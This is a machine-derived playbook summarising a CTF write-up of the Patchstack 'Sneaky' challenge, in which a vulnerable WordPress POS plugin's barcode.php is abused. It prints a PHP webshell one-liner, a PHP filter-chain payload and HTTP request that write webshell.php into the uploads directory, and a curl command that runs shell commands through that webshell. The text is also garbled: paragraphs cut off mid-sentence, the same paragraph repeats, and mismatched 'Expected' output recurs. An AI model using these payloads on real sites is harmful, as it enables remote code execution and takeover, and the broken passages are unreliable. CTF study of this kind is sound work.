# Sneaky

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E8D5C1F81BE41F0A`
> Repository: siunam321/CTF-Writeups
> Original path: Patchstack-Alliance-CTF-S02E01/Sneaky/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Patchstack-Alliance-CTF-S02E01/Sneaky/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Patchstack Alliance CTF S 02 E 01
**Difficulty:** 

## Description

5 solves / 964 points Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Concept

5 solves / 964 points Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Sneaky and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

curl, file, git, docker

## Phases

### enumeration: Enumeration

In this challenge, we can download a file: Just like my writeup for the other challenges, we should first take a look at the server-given/docker/wordpress/toolbox/Makefile file: In here, the WordPress site is installed with 3 plugins, which are mwb-point-of-sale-pos-for-woocommerce, matomo, and koko-analytics. It also set the directory /var/www/html/wp-content/uploads/'s permission to be writable. After a quick look of plugin mwb-point-of-sale-pos-for-woocommerce's source code, we can see that i

```php
<?=`$_GET[0]`;
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Sneaky)-[2025.02.26|19:13:03(HKT)]
└> file attachment.zip 
attachment.zip: Zip archive data, at least v1.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Sneaky)-[2025.02.26|19:13:05(HKT)]
└> unzip attachment.zip 
Archive:  attachment.zip
   creating: server-given/
  inflating: server-given/deploy.sh  
  inflating: server-given/Makefile   
  inflating: server-given/.DS_Store  
  [...]
  inflating: server-given/Dockerfile  
  inflating: server-given/.env       
  inflating: server-given/docker-compose.yml
...
[...]
$(WP_CLI) plugin activate mwb-point-of-sale-pos-for-woocommerce
$(WP_CLI) plugin install matomo --activate
$(WP_CLI) plugin install koko-analytics --activate
[...]
@chmod -R 755 /var/www/html/wp-content/uploads
...
class Pos_For_Woocommerce_Public {
    [...]
    public function mwb_pos_update_manager_profile() {
        check_ajax_referer( 'mwb-pos-operarions', 'security' );
        $user_id = isset( $_POST['manager_key'] ) ? explode( '-', map_deep( wp_unslash( $_POST['manager_key'] ), 'sanitize_text_field' ) ) : '';

        if ( is_array( $user_id ) && isset( $user_id[

### exploitation: Exploitation

Armed with above information, we can use PHP filter chain generator developed by Synackti. We can use this tool to generate a PHP filter chain that converts some of the raw bytes data in the PNG image into our own PHP code: Note: Those A's in the front are padding characters. Otherwise, the < character will be converted into a different character. Also, since we want our injected PNG image file is writing to the file system, not into the temporary file (php://temp), we need to change the PHP fil

Documented artifact:
php://filter/write=convert.iconv.UTF8.CSISO2022KR|convert.base64-encode|[...]|convert.base64-decode/resource=/var/www/html/wp-content/uploads/webshell.php

**Expected:** ┌[siunam♥Mercury]-(/opt/php_filter_chain_generator)-[2025.02.26|20:10:22(HKT)]-[git://main ✔]
└> ./php_filter_chain_generator.py --chain 'AAAAAAA'
[+] The following gadget chain will generate the following code : AAAAAAA (base64 value: QUFBQUFBQTw/cGhwIHN5c3RlbSgkX0dFVFsiY21kIl0pOyA/Pg)
php://filter/convert.iconv.UTF8.CSISO2022KR|convert.base64-encode|[...]|convert.base64-decode/resource=php://temp
...
[...]
@chmod -R 755 /var/www/html/wp-content/uploads

### exploitation: Exploitation (command 2)

Armed with above information, we can use PHP filter chain generator developed by Synackti. We can use this tool to generate a PHP filter chain that converts some of the raw bytes data in the PNG image into our own PHP code: Note: Those A's in the front are padding characters. Otherwise, the < character will be converted into a different character. Also, since we want our injected PNG image file is writing to the file system, not into the temporary file (php://temp), we need to change the PHP fil

Documented artifact:
GET /wp-content/plugins/mwb-point-of-sale-pos-for-woocommerce/package/lib/php-barcode-master/barcode.php?filepath=php://filter/write=convert.iconv.UTF8.CSISO2022KR|[...]|convert.base64-decode/resource=/var/www/html/wp-content/uploads/webshell.php HTTP/1.1
Host: {target_ip}:9108

**Expected:** ┌[siunam♥Mercury]-(/opt/php_filter_chain_generator)-[2025.02.26|20:10:22(HKT)]-[git://main ✔]
└> ./php_filter_chain_generator.py --chain 'AAAAAAA'
[+] The following gadget chain will generate the following code : AAAAAAA (base64 value: QUFBQUFBQTw/cGhwIHN5c3RlbSgkX0dFVFsiY21kIl0pOyA/Pg)
php://filter/convert.iconv.UTF8.CSISO2022KR|convert.base64-encode|[...]|convert.base64-decode/resource=php://temp
...
[...]
@chmod -R 755 /var/www/html/wp-content/uploads

### exploitation: Exploitation (command 3)

Armed with above information, we can use PHP filter chain generator developed by Synackti. We can use this tool to generate a PHP filter chain that converts some of the raw bytes data in the PNG image into our own PHP code: Note: Those A's in the front are padding characters. Otherwise, the < character will be converted into a different character. Also, since we want our injected PNG image file is writing to the file system, not into the temporary file (php://temp), we need to change the PHP fil

```bash
┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Sneaky)-[2025.02.26|20:27:18(HKT)]
└> curl -s --get http://{target_ip}:9108/wp-content/uploads/webshell.php --data-urlencode 'cmd=cat /flag*.txt'
<REDACTED_FLAG>
```

**Expected:** ┌[siunam♥Mercury]-(/opt/php_filter_chain_generator)-[2025.02.26|20:10:22(HKT)]-[git://main ✔]
└> ./php_filter_chain_generator.py --chain 'AAAAAAA'
[+] The following gadget chain will generate the following code : AAAAAAA (base64 value: QUFBQUFBQTw/cGhwIHN5c3RlbSgkX0dFVFsiY21kIl0pOyA/Pg)
php://filter/convert.iconv.UTF8.CSISO2022KR|convert.base64-encode|[...]|convert.base64-decode/resource=php://temp
...
[...]
@chmod -R 755 /var/www/html/wp-content/uploads

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Patchstack-Alliance-CTF-S02E01/Sneaky/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Patchstack-Alliance-CTF-S02E01/Sneaky/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
